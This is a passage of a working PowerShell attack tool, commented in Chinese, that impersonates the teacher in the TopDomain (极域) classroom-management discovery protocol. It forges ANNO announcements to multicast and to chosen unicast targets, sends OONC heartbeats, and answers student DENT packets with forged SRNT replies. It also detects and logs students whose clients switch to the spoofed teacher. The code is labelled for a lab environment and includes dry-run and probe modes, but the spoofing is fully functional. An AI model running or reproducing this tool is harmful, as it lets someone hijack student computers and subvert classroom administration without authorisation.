        Write-Host ("SRNT-HEX={0}" -f $mine2)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine2 -Ref $ref2 -Label 'SRNT'
    }

    # --- OONC（+0x1C 换成同一个 AdvertiseIp）
    $oonc = New-OoncPacket (ConvertTo-Ipv4Bytes $testIp)
    $mine3 = ConvertTo-HexString $oonc
    $ref3  = $script:REF_OONC_HEX.ToLower()
    Write-Host ("[info] OONC 自检：构造 {0} 字节" -f $oonc.Length)
    if ($mine3 -eq $ref3) {
        Write-Host '[ok] OONC 与抓包原文逐字节一致' -ForegroundColor Green
        Write-Host ("OONC-HEX={0}" -f $mine3)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine3 -Ref $ref3 -Label 'OONC'
    }

    if ($ok) {
        Write-Host 'SELFTEST=PASS'
        exit 0
    }
    Write-Host 'SELFTEST=FAIL'
    exit 1
}

# ================================================================ 能力探测

# -ProbeSend 隐含 -Probe（只是把主动检查打开）
if ($ProbeSend) { $Probe = $true }

if ($Probe) {
    $probeMode = 'READONLY'
    if ($ProbeSend) { $probeMode = 'SENDCHECK' }
    Write-Host ('========== 本地能力探测（-Probe 模式 {0}） ==========' -f $probeMode) -ForegroundColor Cyan
    if ($ProbeSend) {
        Write-Host '[probe] -ProbeSend：会瞬时 bind 5512/4705 并 join 组播（join 会发一次 IGMP 成员报告）' -ForegroundColor Yellow
    } else {
        Write-Host '[probe] 只读模式：不建 socket、不发包、不建日志；要 bind/join 实测请加 -ProbeSend' -ForegroundColor Green
    }
    Write-Host ("[probe] 组播组/端口      : {0}:{1}    OONC 目标: 224.50.50.42:4705" -f $Group, $Port)

    $ipList = @(Get-LocalIpv4List)
    Write-Host ("[probe] 本机 IPv4 列表    : {0}" -f ($(if ($ipList.Count -gt 0) { $ipList -join ', ' } else { '(未枚举到)' })))

    # 默认 AdvertiseIp：只读推算（路由表最长前缀 + 最低度量），全程不建 socket
    $probeAdv = $AdvertiseIp
    $probeAdvVia = '显式 -AdvertiseIp'
    if ([string]::IsNullOrWhiteSpace($probeAdv)) {
        $inferred = Get-PrimaryIpv4NoSocket -ProbeHost $Group
        if ($null -ne $inferred) { $probeAdv = $inferred.Ip; $probeAdvVia = $inferred.Via }
    }
    if ($probeAdv) { Write-Host ("[probe] 默认 AdvertiseIp  : {0}   （{1}）" -f $probeAdv, $probeAdvVia) }
    else { Write-Host '[probe] 默认 AdvertiseIp   : (只读推算失败，请显式给 -AdvertiseIp)' }

    Write-Host ''
    Write-Host ('[probe] 到 {0} 的候选出口（只读；最长前缀 → 最低度量）：' -f $Group)
    $cands = @(Get-SourceCandidates -ProbeHost $Group)
    if ($cands.Count -eq 0) {
        Write-Host '  (路由表里没有可用候选)'
    } else {
        $shown = 0
        foreach ($c in $cands) {
            if ($shown -ge 8) { break }
            Write-Host ('  pfx={0,-18} len={1,-3} if={2,-3} ip={3,-16} metric={4}' -f $c.Pfx, $c.Len, $c.Ifx, $c.Ip, $c.Tot)
            $shown++
        }
    }

    Write-Host ''
    $probeOwnPort = Get-UdpPortOwner $Port
    $probeOwnDent = Get-UdpPortOwner $script:DENT_PORT
    Write-Host ("[probe] 占用 {0} 的进程   : {1}" -f $Port, $probeOwnPort)
    Write-Host ("[probe] 占用 {0} 的进程   : {1}" -f $script:DENT_PORT, $probeOwnDent)

    # 主动检查（要建 socket）：由显式开关守卫，只读模式下一次都不进
    $chk = $null
    if ($ProbeSend) { $chk = Invoke-ProbeSendChecks -Group $Group -Port $Port }

    $s1 = 'SKIP'; $s2 = 'SKIP'; $s3 = 'SKIP'; $s4 = 'SKIP'
    if ($null -ne $chk) {
        if ($chk.BindNoReuse.Ok) { $s1 = 'OK' } else { $s1 = 'FAIL' }
        if ($chk.BindReuse.Ok)   { $s2 = 'OK' } else { $s2 = 'FAIL' }
        if ($chk.Bind4705.Ok)    { $s3 = 'OK' } else { $s3 = 'FAIL' }
        if ($chk.JoinGroup.Ok)   { $s4 = 'OK' } else { $s4 = 'FAIL' }
        Write-Host ''
        Write-Host ("[probe] bind 0.0.0.0:{0} (ReuseAddr=off) : {1}" -f $Port, $chk.BindNoReuse.Msg)
        Write-Host ("[probe] bind 0.0.0.0:{0} (ReuseAddr=on)  : {1}" -f $Port, $chk.BindReuse.Msg)
        Write-Host ("[probe] bind 0.0.0.0:{0}                : {1}" -f $script:DENT_PORT, $chk.Bind4705.Msg)
        Write-Host ("[probe] join {0}（临时端口）      : {1}" -f $Group, $chk.JoinGroup.Msg)
    }

    Write-Host ''
    if ($null -ne $chk) {
        if ($chk.BindNoReuse.Ok) {
            Write-Host '[probe] 结论：5512 空闲，默认模式（bind + join）即可跑。' -ForegroundColor Green
        } elseif ($chk.BindReuse.Ok) {
            Write-Host '[probe] 结论：5512 已被占用，但 ReuseAddr 能抢到绑定 —— 用 -ReuseAddr（会与占用者分抢单播）。' -ForegroundColor Yellow
        } else {
            Write-Host '[probe] 结论：5512 抢不到 —— 请用 -NoListen（只发）或 -ListenPort 0（只拿统计）。' -ForegroundColor Yellow
        }
        if (-not $chk.Bind4705.Ok) {
            Write-Host '[probe] 备注：4705 抢不到，-DentReply 将自动降级为只公告（非致命）。' -ForegroundColor Yellow
        }
    } else {
        # 只读：只能看端口表，不能断言能不能 bind —— 如实区分「观测」与「未验证」
        if ($probeOwnPort -eq '无') {
            Write-Host ('[probe] 结论：{0} 当前无进程占用（只读观测；bind 是否成功需加 -ProbeSend 实测）。' -f $Port) -ForegroundColor Green
        } else {
            Write-Host ('[probe] 结论：{0} 被占用 —— {1}；请用 -NoListen（只发）或 -ListenPort 0（只拿统计）。' -f $Port, $probeOwnPort) -ForegroundColor Yellow
        }
        if ($probeOwnDent -ne '无') {
            Write-Host ('[probe] 备注：{0} 被占用 —— -DentReply 预计降级为只公告（非致命）。' -f $script:DENT_PORT) -ForegroundColor Yellow
        }
    }

    Write-Host ''
    Write-Host ("PROBE-MODE={0}" -f $probeMode)
    Write-Host ("PROBE-BIND-PORT-NOREUSE={0}" -f $s1)
    Write-Host ("PROBE-BIND-PORT-REUSE={0}" -f $s2)
    Write-Host ("PROBE-BIND-4705={0}" -f $s3)
    Write-Host ("PROBE-JOIN={0}" -f $s4)
    Write-Host ("PROBE-SOCKETS={0}" -f $script:StatSock)
    Write-Host ("PROBE-FILES={0}" -f $script:StatFile)
    Write-Host ("PROBE-SENDS={0}" -f $script:StatSend)
    Write-Host 'PROBE-DONE'
    exit 0
}

# ================================================================ 参数归一化

if ($Port -lt 1 -or $Port -gt 65535) { throw "端口越界：$Port" }
if ($IntervalMs -lt 10) { Write-Host ("[warn] -IntervalMs {0} 太小，按 10 执行" -f $IntervalMs) -ForegroundColor Yellow; $IntervalMs = 10 }

# 监听端口：-1 = 跟随 -Port；0 = 临时端口
if ($ListenPort -lt 0) { $ListenPort = $Port }
if ($ListenPort -gt 65535) { throw "监听端口越界：$ListenPort" }
if ($OoncIntervalMs -lt 10) { Write-Host ("[warn] -OoncIntervalMs {0} 太小，按 10 执行" -f $OoncIntervalMs) -ForegroundColor Yellow; $OoncIntervalMs = 10 }

# -NoListen 与 -DentReply 都要 bind，互相冲突：只发模式优先
$dentEnabled = [bool]$DentReply
if ($NoListen -and $dentEnabled) {
    Write-Host '[warn] -NoListen 与 -DentReply 冲突（都要求 bind），已忽略 -DentReply，只发包' -ForegroundColor Yellow
    $dentEnabled = $false
}
if ($Seconds -lt 1) { $Seconds = 1 }
if ($Seconds -gt 300) {
    Write-Host ("[warn] -Seconds {0} 超过硬上限 300，按 300 执行" -f $Seconds) -ForegroundColor Yellow
    $Seconds = 300
}

if ([string]::IsNullOrWhiteSpace($AdvertiseIp)) {
    if ($DryRun) {
        # 干跑不许建 socket：改用路由表推算（实测与 Get-PrimaryIpv4 的 UDP connect 选路同值）
        $inferredAdv = Get-PrimaryIpv4NoSocket -ProbeHost $Group
        if ($null -eq $inferredAdv) { throw '不建 socket 的前提下判不出本机 IPv4，请显式指定 -AdvertiseIp' }
        $AdvertiseIp = $inferredAdv.Ip
        Write-Host ("[info] 未给 -AdvertiseIp，干跑按路由表推算本机主 IPv4：{0}（{1}；未建 socket）" -f $AdvertiseIp, $inferredAdv.Via)
    } else {
        $AdvertiseIp = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port
        Write-Host ("[info] 未给 -AdvertiseIp，自动取本机主 IPv4：{0}" -f $AdvertiseIp)
    }
}

$advBytes = ConvertTo-Ipv4Bytes $AdvertiseIp
$advIp    = [System.Net.IPAddress]::new($advBytes)
$advText  = $advIp.ToString()
$advHex   = Get-FieldHex $advBytes 0 4
$anno     = New-AnnoPacket $advBytes
$estCount = [int][Math]::Floor($Seconds * 1000.0 / $IntervalMs)

$ooncText = '关'
$ooncPkt  = $null
# -NoMulticast 同时关掉 OONC —— 它也是往组播组发
$ooncEnabled = [bool]$AlsoOonc
if ($NoMulticast -and $ooncEnabled) {
    Write-Host '[warn] -NoMulticast 生效：跳过 224.50.50.42 的 OONC' -ForegroundColor Yellow
    $ooncEnabled = $false
}
if ($ooncEnabled) {
    $ooncText = ('开（224.50.50.42:4705，每 {0} ms 一份 44 字节）' -f $OoncIntervalMs)
    $ooncPkt  = New-OoncPacket $advBytes
}

# 单播目标展开。注意：这里**不做**「必须与本机同网段」的校验 ——
# 学生端只按 tag/版本过滤并丢弃「源 IP 等于自己或 0」的包，不看目的地址，
# 所以任意 IPv4 都可以作为 -AdvertiseIp，也可把 ANNO 单播给任意可达地址。
if ($UnicastPort -lt 1 -or $UnicastPort -gt 65535) { throw "单播端口越界：$UnicastPort" }
$uniEps = @()
foreach ($raw in @($UnicastTarget)) {
    if ($null -eq $raw) { continue }
    foreach ($one in @($raw -split '[,;\s]+')) {
        $s = $one.Trim()
        if ($s -eq '') { continue }
        $ub = ConvertTo-Ipv4Bytes $s
        $uniEps += [System.Net.IPEndPoint]::new([System.Net.IPAddress]::new($ub), $UnicastPort)
    }
}
$uniDedup = @{}
$uniClean = @()
foreach ($e in $uniEps) {
    $k = $e.ToString()
    if (-not $uniDedup.ContainsKey($k)) { $uniDedup[$k] = $true; $uniClean += $e }
}
$uniEps = $uniClean
$uniText = '关'
if ($uniEps.Count -gt 0) { $uniText = (($uniEps | ForEach-Object { $_.ToString() }) -join ', ') }

# 报文真正的源地址（用于日志显示）：绑了具体地址就用它，绑 0.0.0.0 就问到组播地址的出口选路结果
# 注意：这一步会创建 1 个瞬时 socket（选路用），所以刻意放在 -Probe / -DryRun 两条只读分支之后。

if ([string]::IsNullOrWhiteSpace($LogPath)) {
    $stamp  = Get-Date -Format 'yyyyMMdd-HHmmss'
    $logDir = Join-Path (Get-Location).Path 'discovery_spoof_logs'
    $LogPath = Join-Path $logDir ('{0}.csv' -f $stamp)
}

# ================================================================ 干跑

if ($DryRun) {
    $dentText = '关'
    if ($dentEnabled) { $dentText = ('开（绑定 {0}:4705，回 SRNT → <学生IP>:4705）' -f $BindIp) }

    if ($NoListen) {
        $listenText = '只发（-NoListen：不 bind、不 join）'
    } elseif ($ListenPort -eq 0) {
        $listenText = ('{0}:0（临时端口）' -f $BindIp)
    } else {
        $listenText = ('{0}:{1}' -f $BindIp, $ListenPort)
        if ($ReuseAddr) { $listenText += '（先设 SO_REUSEADDR 再 bind）' }
    }

    Write-Host '========== DryRun：不建 socket、不发包、不建日志目录 ==========' -ForegroundColor Cyan
    Write-Host ("[info] AdvertiseIp  = {0}  ({1})" -f $advText, $advHex)
    Write-Host ("[info] 组播目标     = {0}:{1}" -f $Group, $Port)
    Write-Host ("[info] 发送间隔     = {0} ms（约 {1:N1} 次/秒）" -f $IntervalMs, (1000.0 / $IntervalMs))
    Write-Host ("[info] 持续时长     = {0} s（硬上限 300），预计发 {1} 份" -f $Seconds, $estCount)
    Write-Host ("[info] 监听         = {0}" -f $listenText)
    if ($NoMulticast) { Write-Host '[info] 组播发送     = 关（-NoMulticast）' }
    else { Write-Host ("[info] 组播发送     = {0}:{1}" -f $Group, $Port) }
    Write-Host ("[info] 单播注入     = {0}" -f $uniText)
    Write-Host ("[info] OONC 通道    = {0}" -f $ooncText)
    Write-Host ("[info] DENT 应答    = {0}" -f $dentText)
    Write-Host ("[info] 日志路径     = {0}（干跑不创建）" -f $LogPath)
    Write-Host ''
    Write-Host '[info] 将发送的 72 字节 ANNO：'
    foreach ($l in (Format-HexDump $anno)) { Write-Host ('  ' + $l) }
    Write-Host ("ANNO-HEX={0}" -f (ConvertTo-HexString $anno))

    $ooncDry = New-OoncPacket $advBytes
    $ooncDryTag = '本次不发：未给 -AlsoOonc'
    if ($ooncEnabled) { $ooncDryTag = '本次会发' }
    Write-Host ''
    Write-Host ('[info] 44 字节 OONC（{0}）：' -f $ooncDryTag)
    foreach ($l in (Format-HexDump $ooncDry)) { Write-Host ('  ' + $l) }
    Write-Host ("OONC-HEX={0}" -f (ConvertTo-HexString $ooncDry))

    Write-Host ''
    Write-Host '[info] 112 字节 CANC（本工具不构造也不发送，抓包原文，供对拍 captures/discover_other_tags.txt）：'
    foreach ($l in (Format-HexDump $script:CANC_REF)) { Write-Host ('  ' + $l) }
    Write-Host ("CANC-REF-HEX={0}" -f (ConvertTo-HexString $script:CANC_REF))

    Write-Host ''
    Write-Host ("[info] 副作用计数   = socket {0} 个、发送 {1} 份、日志文件 {2} 个（干跑必须全 0）" -f $script:StatSock, $script:StatSend, $script:StatFile)
    Write-Host ("DRYRUN-SOCKETS={0}" -f $script:StatSock)
    Write-Host ("DRYRUN-SENDS={0}" -f $script:StatSend)
    Write-Host ("DRYRUN-FILES={0}" -f $script:StatFile)
    Write-Host '[ok] 干跑完成，未建 socket、未发送任何报文、未建日志' -ForegroundColor Green
    exit 0
}

# ================================================================ 实跑

# 报文真正的源地址（用于日志显示）：绑了具体地址就用它，绑 0.0.0.0 就问一次到组播地址的出口选路结果。
# 这一步会建 1 个瞬时 socket，因此**必须在 -DryRun / -Probe 两条只读分支之后**才执行。
$effectiveSrcIp = $BindIp
if ($BindIp -eq '0.0.0.0') {
    try { $effectiveSrcIp = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port } catch { $effectiveSrcIp = '0.0.0.0' }
}

$dentText = '关'
if ($dentEnabled) { $dentText = ('开（{0}:4705 → SRNT）' -f $BindIp) }

if ($NoListen) { $listenText = '只发（-NoListen）' }
elseif ($ListenPort -eq 0) { $listenText = ('{0}:0 临时端口' -f $BindIp) }
else { $listenText = ('{0}:{1}' -f $BindIp, $ListenPort) }

$reuseText = '关'
if ($ReuseAddr) { $reuseText = '开' }

Write-Host ''
Write-Host '============ 极域发现期教师身份冒充（实验室环境） ============' -ForegroundColor Cyan
Write-Host ("[info] AdvertiseIp = {0}  ->  组播 {1}:{2}" -f $advText, $Group, $Port)
Write-Host ("[info] 间隔 {0} ms（约 {1:N1} 次/秒），时长 {2} s" -f $IntervalMs, (1000.0 / $IntervalMs), $Seconds)
Write-Host ("[info] 监听 = {0}，ReuseAddr = {1}" -f $listenText, $reuseText)
if ($NoMulticast) { Write-Host '[info] 组播发送 = 关（-NoMulticast）' } else { Write-Host ("[info] 组播发送 = {0}:{1}" -f $Group, $Port) }
Write-Host ("[info] 单播注入 = {0}" -f $uniText)
Write-Host ("[info] OONC = {0}" -f $ooncText)
Write-Host ("[info] DENT 应答 = {0}" -f $dentText)
Write-Host ("[info] 日志 = {0}" -f $LogPath)
Write-Host '[info] 判据：RX 里 tag=ANNO 且 +0x08=0，或 tag=MESS 且 +0x0C=本方冒充 IP，即对方已改挂'
Write-Host ''

if ([string]::IsNullOrWhiteSpace($logDir)) { $logDir = Split-Path -Parent $LogPath }
if ([string]::IsNullOrWhiteSpace($logDir)) { $logDir = (Get-Location).Path }

$groupAddr = [System.Net.IPAddress]::Parse($Group)
$groupEp   = [System.Net.IPEndPoint]::new($groupAddr, $Port)
$ooncEp    = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse('224.50.50.42'), 4705)

$udp        = $null
$dentSock   = $null
$logWriter  = $null
$joined     = $false
$listenState = 'nolisten'      # ok / degraded / nolisten —— 写进 CSV 的 Note

$sentCount = 0
$sendErr   = 0
$uniCount  = 0
$uniErr    = 0
$recvCount = 0
$suspectCount = 0
$dentCount = 0
$srntCount = 0
$ooncCount = 0
$ooncErr   = 0

try {
    # ---- CSV（UTF-8 带 BOM，Excel 直接开不乱码；目录自建）—— 全脚本唯一的文件创建点
    $logWriter = New-SpoofLogWriter -Dir $logDir -Path $LogPath
    $script:LogWriter = $logWriter
    $logWriter.WriteLine('Timestamp,Kind,Src,Dst,Len,Tag,Off08,Off0C,Off14,Off20,Note')

    # ---- 组播 socket：能听就 bind（先 bind 后 join）再收发同一个；听不了就只发
    $udp = New-SpoofUdpClient -Site 'main'
    if ($NoListen) {
        $listenState = 'nolisten'
        $udp.MulticastLoopback = $true
        Write-Host '[info] -NoListen：只发包，不 bind、不 join 组播' -ForegroundColor Green
    } else {
        if ($ReuseAddr) {
            $udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
        }
        $bound = $false
        try {
            $udp.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($BindIp), $ListenPort))
            $bound = $true
            $listenState = 'ok'
            $actualPort = $ListenPort
            try { $actualPort = ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint).Port } catch { }
            Write-Host ("[info] 已绑定 {0}:{1}（listen=ok）" -f $BindIp, $actualPort) -ForegroundColor Green
            Write-Host '[info] LISTEN=ok'
        } catch {
            $listenState = 'degraded'
            Write-Host ("[warn] BIND-FAILED：绑定 {0}:{1} 失败，降级为只发（CSV 里记 listen=degraded）。原因：{2}" -f $BindIp, $ListenPort, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host '[warn] LISTEN=degraded'
            try { $udp.Close() } catch { }
            $udp = New-SpoofUdpClient -Site 'main-after-degrade'
        }

        # 先 bind 后 join
        if ($bound) {
            try {
                if ($BindIp -eq '0.0.0.0') { $udp.JoinMulticastGroup($groupAddr) }
                else { $udp.JoinMulticastGroup($groupAddr, [System.Net.IPAddress]::Parse($BindIp)) }
                $joined = $true
                Write-Host ('[info] 已加入组播 {0}' -f $Group) -ForegroundColor Green
                if ($ListenPort -ne $Port) {
                    Write-Host ("[warn] 监听端口 {0} ≠ 组播端口 {1}：收不到 225.2.2.1:{1} 的组播，只能拿到本端口的零星报文" -f $ListenPort, $Port) -ForegroundColor Yellow
                }
            } catch {
                Write-Host ("[warn] 加入组播 {0} 失败，继续只发不收：{1}" -f $Group, $_.Exception.Message) -ForegroundColor Yellow
            }
        }
        $udp.MulticastLoopback = $true
    }

    # ---- DENT 应答 socket（独占 4705；抢不到不致命）
    if ($dentEnabled) {
        $dentSock = New-SpoofUdpClient -Site 'dent-4705'
        try {
            $dentSock.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($BindIp), $script:DENT_PORT))
            Write-Host ("[info] DENT 应答已开启：绑定 {0}:{1}" -f $BindIp, $script:DENT_PORT) -ForegroundColor Green
            Write-Host '[info] DENT-REPLY=BOUND'
        } catch {
            Write-Host ("[warn] 绑定 {0}:{1} 失败，DENT 应答不可用，继续只做公告（可能是 StudentMain 已占用）。原因：{2}" -f $BindIp, $script:DENT_PORT, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host '[warn] DENT-REPLY=BIND-FAILED'
            try { $dentSock.Close() } catch { }
            $dentSock = $null
        }
    }

    # ---- 主循环：一个线程里同时干「按间隔发」和「把收到的都读掉」
    $txSrcText = ''
    $swatch     = [System.Diagnostics.Stopwatch]::StartNew()
    $deadlineMs = [int64]$Seconds * 1000
    $nextSendMs = [int64]0
    $nextOoncMs = [int64]0
    $pollBase   = [int]$IntervalMs
    if ($ooncEnabled -and $OoncIntervalMs -lt $pollBase) { $pollBase = [int]$OoncIntervalMs }
    $pollMs     = [int][Math]::Max(5, [Math]::Min(20, [int]($pollBase / 4)))
    $lastStatMs = [int64]0

    while ($swatch.ElapsedMilliseconds -lt $deadlineMs) {
        $nowMs = $swatch.ElapsedMilliseconds

        # ---- A 公告：组播（除非 -NoMulticast）+ 逐目标单播，同一拍
        if ($nowMs -ge $nextSendMs) {
            if (-not $NoMulticast) {
                try {
                    [void](Send-SpoofDatagram -Client $udp -Bytes $anno -Endpoint $groupEp)
                    $sentCount++
                    if (-not $txSrcText) {
                        try { $txSrcText = (Format-TxSrc ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint) $effectiveSrcIp) } catch { }
                        if (-not $txSrcText) { $txSrcText = ('{0}:{1}' -f $effectiveSrcIp, $Port) }
                    }
                    Write-LogRow -Kind 'TX' -Src $txSrcText -Dst ('{0}:{1}' -f $Group, $Port) -Bytes $anno -Note ('announce #{0} adv={1} listen={2}' -f $sentCount, $advText, $listenState)
                } catch {
                    $sendErr++
                    if ($sendErr -le 3) { Write-Host ("[warn] ANNO 组播发送失败：{0}" -f $_.Exception.Message) -ForegroundColor Yellow }
                }
            }
            foreach ($uep in $uniEps) {
                try {
                    [void](Send-SpoofDatagram -Client $udp -Bytes $anno -Endpoint $uep)
                    $uniCount++
                    if (-not $txSrcText) {
                        try { $txSrcText = (Format-TxSrc ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint) $effectiveSrcIp) } catch { }
                        if (-not $txSrcText) { $txSrcText = ('{0}:{1}' -f $effectiveSrcIp, $Port) }
                    }
                    Write-LogRow -Kind 'TX' -Src $txSrcText -Dst $uep.ToString() -Bytes $anno -Note ('unicast #{0} adv={1} listen={2}' -f $uniCount, $advText, $listenState)
                } catch {
                    $uniErr++
                    if ($uniErr -le 3) { Write-Host ("[warn] ANNO 单播到 {0} 失败：{1}" -f $uep.ToString(), $_.Exception.Message) -ForegroundColor Yellow }
                }
            }
            $nextSendMs = $nowMs + $IntervalMs
        }

        # ---- F OONC 通道（224.50.50.42:4705，44 字节心跳）
        if ($ooncEnabled -and $nowMs -ge $nextOoncMs) {
            try {
                [void](Send-SpoofDatagram -Client $udp -Bytes $ooncPkt -Endpoint $ooncEp)
                $ooncCount++
                if (-not $txSrcText) {
                    try { $txSrcText = (Format-TxSrc ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint) $effectiveSrcIp) } catch { }
                    if (-not $txSrcText) { $txSrcText = ('{0}:{1}' -f $effectiveSrcIp, $Port) }
                }
                Write-LogRow -Kind 'TX' -Src $txSrcText -Dst '224.50.50.42:4705' -Bytes $ooncPkt -Note ('oonc #{0} adv={1} off1C={2} listen={3}' -f $ooncCount, $advText, (Get-FieldHex $ooncPkt 0x1C 4), $listenState)
            } catch {
                $ooncErr++
                if ($ooncErr -le 3) { Write-Host ("[warn] OONC 发送失败：{0}" -f $_.Exception.Message) -ForegroundColor Yellow }
            }
            $nextOoncMs = $nowMs + $OoncIntervalMs
        }

        # ---- B 监听组播
        if ($joined) {
            $drain = 0
            while ($drain -lt 64) {
                $avail = 0
                try { $avail = $udp.Available } catch { break }
                if ($avail -le 0) { break }
                $drain++
                $rep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
                try { $data = $udp.Receive([ref]$rep) } catch { break }

                $recvCount++
                $srcTxt = '{0}:{1}' -f $rep.Address.ToString(), $rep.Port
                $tag = ''
                if ($data.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($data, 0, 4) }
                $h08 = Get-FieldHex $data 0x08 4
                $h0C = Get-FieldHex $data 0x0C 4
                $h14 = Get-FieldHex $data 0x14 4
                $h20 = Get-FieldHex $data 0x20 4

                $note = ''
                $suspect = $false
                if ($tag -eq 'ANNO') {
                    if ($h08 -eq '00000000') {
                        $suspect = $true
                        $note = 'SUSPECT_HIJACK 学生角色公告：对方把我方当教师'
                    } elseif ($h14 -eq $advHex) {
                        $note = 'self-loop 本机公告回环'
                    } else {
                        $note = 'other-teacher 其它教师公告（Off14 非本方）'
                    }
                } elseif ($tag -eq 'MESS') {
                    if ($h0C -eq $advHex) {
                        $suspect = $true
                        $note = 'SUSPECT_HIJACK MESS +0x0C 回显本方冒充 IP'
                    } else {
                        $note = 'MESS +0x0C 非本方'
                    }
                } elseif ($tag -eq 'DENT') {
                    $note = 'DENT 出现在组播端口（异常）'
                }

                Write-LogRow -Kind 'RX' -Src $srcTxt -Dst ('{0}:{1}' -f $Group, $Port) -Bytes $data -Note $note
                if ($suspect) {
                    $suspectCount++
                    Write-Suspect -Src $srcTxt -Tag $tag -Len $data.Length -Hex08 $h08 -Hex14 $h14 -Why $note
                }
            }
        }

        # ---- C DENT → SRNT
        if ($null -ne $dentSock) {
            $drain2 = 0
            while ($drain2 -lt 32) {
                $avail2 = 0
                try { $avail2 = $dentSock.Available } catch { break }
                if ($avail2 -le 0) { break }
                $drain2++
                $drep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
                try { $d = $dentSock.Receive([ref]$drep) } catch { break }

                $srcTxt = '{0}:{1}' -f $drep.Address.ToString(), $drep.Port
                $tag = ''
                if ($d.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($d, 0, 4) }

                if ($tag -eq 'DENT' -and $d.Length -eq $script:DENT_LEN) {
                    $dentCount++
                    $guid = New-Object byte[] 16
                    [Array]::Copy($d, 0x0C, $guid, 0, 16)
                    $cnt = New-Object byte[] 4
                    [Array]::Copy($d, 0x24, $cnt, 0, 4)
                    $srnt = New-SrntPacket -Guid $guid -CounterBytes $cnt

                    $dstPort = $script:DENT_PORT
                    if ($DentReplyToSourcePort) { $dstPort = $drep.Port }
                    $dstEp = [System.Net.IPEndPoint]::new($drep.Address, $dstPort)

                    $back = ''
                    try {
                        [void](Send-SpoofDatagram -Client $dentSock -Bytes $srnt -Endpoint $dstEp)
                        $srntCount++
                        $back = 'ok'
                    } catch {
                        $back = 'FAIL ' + $_.Exception.Message
                    }

                    $note = ('DENT->SRNT cnt=0x{0} guid={1} dst={2} {3}' -f (ConvertTo-HexString $cnt), (ConvertTo-HexString $guid), $dstEp.ToString(), $back)
                    Write-LogRow -Kind 'DENT' -Src $srcTxt -Dst ('{0}:{1}' -f $effectiveSrcIp, $script:DENT_PORT) -Bytes $d -Note $note
                    Write-Host ("[dent] {0}  DENT {1}B  cnt=0x{2}  ->  SRNT 42B  dst={3}  {4}" -f (Get-Date -Format 'HH:mm:ss.fff'), $d.Length, (ConvertTo-HexString $cnt), $dstEp.ToString(), $back) -ForegroundColor Cyan
                } else {
                    $note = 'non-DENT'
                    if ($tag -eq 'SRNT') { $note = ('SRNT cnt=0x{0}' -f (Get-FieldHex $d 0x1C 4)) }
                    Write-LogRow -Kind 'RX4705' -Src $srcTxt -Dst ('{0}:{1}' -f $effectiveSrcIp, $script:DENT_PORT) -Bytes $d -Note $note
                }
            }
        }

        # ---- 状态行
        if (($nowMs - $lastStatMs) -ge 5000) {
            $lastStatMs = $nowMs
            $extra = ''
            if ($uniEps.Count -gt 0) { $extra += ('  单播 {0}' -f $uniCount) }
            if ($ooncEnabled) { $extra += ('  OONC {0}' -f $ooncCount) }
            Write-Host ("[stat] t={0,5:N1}s  组播 {1}  收到 {2}  改挂命中 {3}  DENT {4}/SRNT {5}{6}  listen={7}" -f ($nowMs / 1000.0), $sentCount, $recvCount, $suspectCount, $dentCount, $srntCount, $extra, $listenState)
        }

        Start-Sleep -Milliseconds $pollMs
    }
} finally {
    $script:LogWriter = $null
    if ($null -ne $logWriter) { try { $logWriter.Dispose() } catch { } }
    if ($null -ne $dentSock)  { try { $dentSock.Close() } catch { } }
    if ($null -ne $udp) {
        try { if ($joined) { $udp.DropMulticastGroup($groupAddr) } } catch { }
        try { $udp.Close() } catch { }
    }
}

Write-Host ''
$ooncSummary = ''
if ($ooncEnabled) { $ooncSummary = ('；OONC {0} 份（失败 {1}）' -f $ooncCount, $ooncErr) }
$uniPart = '单播 关'
if ($uniEps.Count -gt 0) { $uniPart = ('单播 {0} 份（失败 {1}，目标 {2} 个）' -f $uniCount, $uniErr, $uniEps.Count) }
Write-Host ("[done] 组播 ANNO {0}（失败 {1}）；{2}；收到 {3} 帧（改挂命中 {4}）；DENT {5}/SRNT {6}{7}；listen={8}" -f $sentCount, $sendErr, $uniPart, $recvCount, $suspectCount, $dentCount, $srntCount, $ooncSummary, $listenState) -ForegroundColor Green
Write-Host ("[log] {0}" -f $LogPath)
Write-Host '[hint] 改挂确证看 CSV：Kind=RX 且 (Tag=MESS 且 Off0C=本方 IP) 或 (Tag=ANNO 且 Off08=00000000)'
Write-Host '[hint] 恢复：停掉本脚本后学生可能仍挂在本方 IP 上，需重启 StudentMain 或等它重新发现真教师'
Write-Host ("RUN-SOCKETS={0}  RUN-SENDS={1}  RUN-FILES={2}" -f $script:StatSock, $script:StatSend, $script:StatFile)

if ($sentCount -eq 0 -and $uniCount -eq 0) { exit 4 }
exit 0
